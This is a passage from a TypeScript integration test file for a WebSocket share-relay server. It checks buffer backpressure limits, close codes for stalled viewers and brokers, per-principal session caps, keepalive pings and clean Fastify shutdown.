    const pending1Closed = new Promise<void>((resolve) => pending1.once("close", () => resolve()));
    pending1.close();
    await pending1Closed;
    await new Promise((r) => setTimeout(r, 20));

    const b1 = trackWs(
      new WebSocket(`${wsBase}/v1/share/relay`, {
        headers: { authorization: `Bearer ${acct1.agentToken}` },
      }),
    );
    const q1 = createMessageQueue(b1);
    await waitForOpen(b1);
    b1.send(JSON.stringify({ relay: "register" }));
    expect((await q1.nextJson<{ relay: string }>()).relay).toBe("ready");
  });

  it("bounds outbound send buffers by dropping frames on backpressure and closing severely stalled viewers (1008)", async () => {
    const { httpBase, wsBase, deps } = await startTestServer({
      shareRelayMaxViewerFrameBufferedBytes: 1_024,
      shareRelayMaxViewerHardBufferedBytes: 32 * 1024,
    });
    const { agentToken } = await createPairedAccountAndTokens(deps);

    const brokerWs = trackWs(
      new WebSocket(`${wsBase}/v1/share/relay`, {
        headers: { authorization: `Bearer ${agentToken}` },
      }),
    );
    const brokerQ = createMessageQueue(brokerWs);
    await waitForOpen(brokerWs);
    brokerWs.send(JSON.stringify({ relay: "register" }));
    const ready = await brokerQ.nextJson<{ relay: string; ticket: string }>();

    const firstGet = await fetch(`${httpBase}/s/${ready.ticket}/`);
    const cookiePair = extractShareCookiePair(firstGet.headers.get("set-cookie"));
    expect((await brokerQ.nextJson<{ relay: string }>()).relay).toBe("ticket_redeemed");

    const viewerWs = trackWs(
      new WebSocket(`${wsBase}/s/${ready.ticket}/stream`, {
        headers: { origin: httpBase, cookie: cookiePair },
      }),
    );
    const receivedFrames: string[] = [];
    viewerWs.on("message", (raw) => {
      receivedFrames.push(Buffer.from(raw as Buffer).toString("utf8"));
    });
    await waitForOpen(viewerWs);
    const opened = await brokerQ.nextJson<{ relay: string; connId: string }>();
    expect(opened.relay).toBe("viewer_open");

    // 1. Burst of transient `frame` payloads exceeding the 1 KB frame buffer bound:
    //    excess frames are dropped while the viewer remains connected.
    const framePayload = JSON.stringify({ type: "frame", data: "f".repeat(8 * 1024) });
    for (let i = 0; i < 30; i += 1) {
      brokerWs.send(JSON.stringify({ relay: "to_viewer", connId: opened.connId, data: framePayload }));
    }
    await new Promise((r) => setTimeout(r, 80));
    expect(viewerWs.readyState).toBe(WebSocket.OPEN);
    expect(receivedFrames.length).toBeLessThan(30);

    // 2. Non-frame control payload exceeding the 32 KB hard buffer cap closes the
    //    stalled viewer with 1008 (`slow_viewer`) instead of queueing unbounded memory.
    const oversizedControl = JSON.stringify({ type: "control", pad: "x".repeat(48 * 1024) });
    brokerWs.send(
      JSON.stringify({ relay: "to_viewer", connId: opened.connId, data: oversizedControl }),
    );

    const closedNotification = await brokerQ.nextJson<{
      relay: string;
      connId: string;
      code: number;
      reason: string;
    }>(4_000);
    expect(closedNotification).toEqual({
      relay: "viewer_close",
      connId: opened.connId,
      code: 1008,
      reason: "slow_viewer",
    });
  });

  it("bounds broker-bound control messages (viewer_open/viewer_close) against stalled brokers and holds capacity until closing sockets finish closing", async () => {
    // 1. Reconnecting a viewer against a stalled broker when `viewer_close` itself
    //    exceeds `maxBrokerBufferedBytes` must tear down the session, close BOTH
    //    the prior and replacement viewer sockets, and allow `fastify.close()` to complete.
    const serverA = await startTestServer({
      shareRelayMaxConcurrentSessions: 5,
      shareRelayMaxSessionsPerPrincipal: 1,
      shareRelayMaxBrokerBufferedBytes: 240,
    });
    const acctA = await createPairedAccountAndTokens(serverA.deps);

    let serverBrokerSocket: Duplex | null = null;
    serverA.app.server.prependListener("upgrade", (req, socket) => {
      if ((req.url ?? "").split("?", 2)[0] === "/v1/share/relay" && serverBrokerSocket === null) {
        serverBrokerSocket = socket;
      }
    });

    const brokerWs = trackWs(
      new WebSocket(`${serverA.wsBase}/v1/share/relay`, {
        headers: { authorization: `Bearer ${acctA.agentToken}` },
      }),
    );
    const brokerQ = createMessageQueue(brokerWs);
    await waitForOpen(brokerWs);
    brokerWs.send(JSON.stringify({ relay: "register" }));
    const ready = await brokerQ.nextJson<{ relay: string; ticket: string }>();

    const firstGet = await fetch(`${serverA.httpBase}/s/${ready.ticket}/`);
    const cookiePair = extractShareCookiePair(firstGet.headers.get("set-cookie"));
    expect((await brokerQ.nextJson<{ relay: string }>()).relay).toBe("ticket_redeemed");

    // Cork the server-side broker socket so `v1`'s `viewer_open` (~144 B) stays
    // buffered (< 240 B limit), then `v2`'s reconnect triggers `viewer_close` (~97 B)
    // which pushes buffered bytes over 240 B ON `viewer_close` itself.
    expect(serverBrokerSocket).not.toBeNull();
    const brokerClosed = new Promise<void>((resolve) => brokerWs.once("close", () => resolve()));
    (serverBrokerSocket as unknown as { cork: () => void }).cork();

    // While stalled broker is open, principal cap rejects additional broker sockets with 429.
    expect(
      (
        await waitForUnexpectedResponse(`${serverA.wsBase}/v1/share/relay`, {
          authorization: `Bearer ${acctA.agentToken}`,
        })
      ).statusCode,
    ).toBe(429);

    const v1 = trackWs(
      new WebSocket(`${serverA.wsBase}/s/${ready.ticket}/stream?frameInput=1&w=390&h=844&dpr=3`, {
        headers: { origin: serverA.httpBase, cookie: cookiePair },
      }),
    );
    const v1Closed = new Promise<number>((resolve) => v1.once("close", (code) => resolve(code)));
    await waitForOpen(v1);

    const v2 = trackWs(
      new WebSocket(`${serverA.wsBase}/s/${ready.ticket}/stream?frameInput=1&w=844&h=390&dpr=3`, {
        headers: { origin: serverA.httpBase, cookie: cookiePair },
      }),
    );
    const v2Closed = new Promise<number>((resolve) => v2.once("close", (code) => resolve(code)));
    await waitForOpen(v2).catch(() => undefined);

    // Both viewer sockets and the stalled broker socket must close promptly (no orphaned v2).
    const [v1Code, v2Code] = await Promise.race([
      Promise.all([v1Closed, v2Closed, brokerClosed]).then(([c1, c2]) => [c1, c2] as const),
      new Promise<never>((_, reject) =>
        setTimeout(() => reject(new Error("Timed out waiting for v1, v2, and broker to close")), 2_000),
      ),
    ]);
    expect(v1Code).toBe(4000);
    expect(v2Code).toBe(1000);

    // Session is torn down; subsequent viewer reconnect returns 404.
    const postTeardownStatus = (
      await waitForUnexpectedResponse(`${serverA.wsBase}/s/${ready.ticket}/stream`, {
        origin: serverA.httpBase,
        cookie: cookiePair,
      })
    ).statusCode;
    expect(postTeardownStatus).toBe(404);

    // Once broker socket closed, capacity is freed and a fresh broker registers cleanly.
    const freshBroker = trackWs(
      new WebSocket(`${serverA.wsBase}/v1/share/relay`, {
        headers: { authorization: `Bearer ${acctA.agentToken}` },
      }),
    );
    const freshQ = createMessageQueue(freshBroker);
    await waitForOpen(freshBroker);
    freshBroker.send(JSON.stringify({ relay: "register" }));
    expect((await freshQ.nextJson<{ relay: string }>()).relay).toBe("ready");

    // Fastify shutdown must complete cleanly without hanging on any untracked socket.
    await Promise.race([
      serverA.app.close(),
      new Promise<never>((_, reject) =>
        setTimeout(() => reject(new Error("Timed out waiting for fastify.close()")), 2_000),
      ),
    ]);

    // 2. Closing broker socket that has not finished its close handshake MUST continue
    //    holding its capacity reservation until it actually closes (or the close watchdog fires).
    const serverB = await startTestServer({
      shareRelayMaxConcurrentSessions: 5,
      shareRelayMaxSessionsPerPrincipal: 1,
      shareRelayRegisterTimeoutMs: 100,
      shareRelayCloseHandshakeTimeoutMs: 400,
    });
    const acctB = await createPairedAccountAndTokens(serverB.deps);

    const closingBroker = trackWs(
      new WebSocket(`${serverB.wsBase}/v1/share/relay`, {
        headers: { authorization: `Bearer ${acctB.agentToken}` },
      }),
    );
    const closingBrokerEnded = new Promise<void>((resolve) =>
      closingBroker.once("close", () => resolve()),
    );
    await waitForOpen(closingBroker);
    const rawClosingSocket = (
      closingBroker as unknown as { _socket?: { pause: () => void; resume: () => void } }
    )._socket;
    rawClosingSocket?.pause();

    // Wait past registerTimeoutMs (100ms) so server initiates graceful close(4008),
    // while still before closeHandshakeTimeoutMs (400ms) so socket stays CLOSING.
    await new Promise((r) => setTimeout(r, 170));
    expect(
      (
        await waitForUnexpectedResponse(`${serverB.wsBase}/v1/share/relay`, {
          authorization: `Bearer ${acctB.agentToken}`,
        })
      ).statusCode,
    ).toBe(429);

    // Once the close-handshake watchdog terminates the stalled socket, capacity is released.
    rawClosingSocket?.resume();
    await closingBrokerEnded;
    await new Promise((r) => setTimeout(r, 20));

    const replacementBroker = trackWs(
      new WebSocket(`${serverB.wsBase}/v1/share/relay`, {
        headers: { authorization: `Bearer ${acctB.agentToken}` },
      }),
    );
    const replacementQ = createMessageQueue(replacementBroker);
    await waitForOpen(replacementBroker);
    replacementBroker.send(JSON.stringify({ relay: "register" }));
    expect((await replacementQ.nextJson<{ relay: string }>()).relay).toBe("ready");
  });

  it("sends ping/pong keepalives and closes cleanly on fastify.close() while relay sockets are active", async () => {
    const { app, httpBase, wsBase, deps } = await startTestServer({
      shareRelayPingIntervalMs: 40,
    });
    const { agentToken } = await createPairedAccountAndTokens(deps);

    const brokerWs = trackWs(
      new WebSocket(`${wsBase}/v1/share/relay`, {
        headers: { authorization: `Bearer ${agentToken}` },
      }),
    );
    const brokerQ = createMessageQueue(brokerWs);
    let brokerPings = 0;
    brokerWs.on("ping", () => {
      brokerPings += 1;
    });
    await waitForOpen(brokerWs);
    brokerWs.send(JSON.stringify({ relay: "register" }));
    const ready = await brokerQ.nextJson<{ relay: string; ticket: string }>();

    const firstGet = await fetch(`${httpBase}/s/${ready.ticket}/`);
    const cookiePair = extractShareCookiePair(firstGet.headers.get("set-cookie"));

    const viewerWs = trackWs(
      new WebSocket(`${wsBase}/s/${ready.ticket}/stream`, {
        headers: { origin: httpBase, cookie: cookiePair },
      }),
    );
    let viewerPings = 0;
    viewerWs.on("ping", () => {
      viewerPings += 1;
    });
    await waitForOpen(viewerWs);

    // Wait briefly for keepalive pings on both legs.
    await new Promise((r) => setTimeout(r, 120));
    expect(brokerPings).toBeGreaterThanOrEqual(1);
    expect(viewerPings).toBeGreaterThanOrEqual(1);

    // Closing Fastify must tear down active relay sockets without hanging.
    const brokerClosed = new Promise<void>((resolve) => brokerWs.once("close", () => resolve()));
    const viewerClosed = new Promise<void>((resolve) => viewerWs.once("close", () => resolve()));
    await app.close();
    await Promise.all([brokerClosed, viewerClosed]);
  });
});
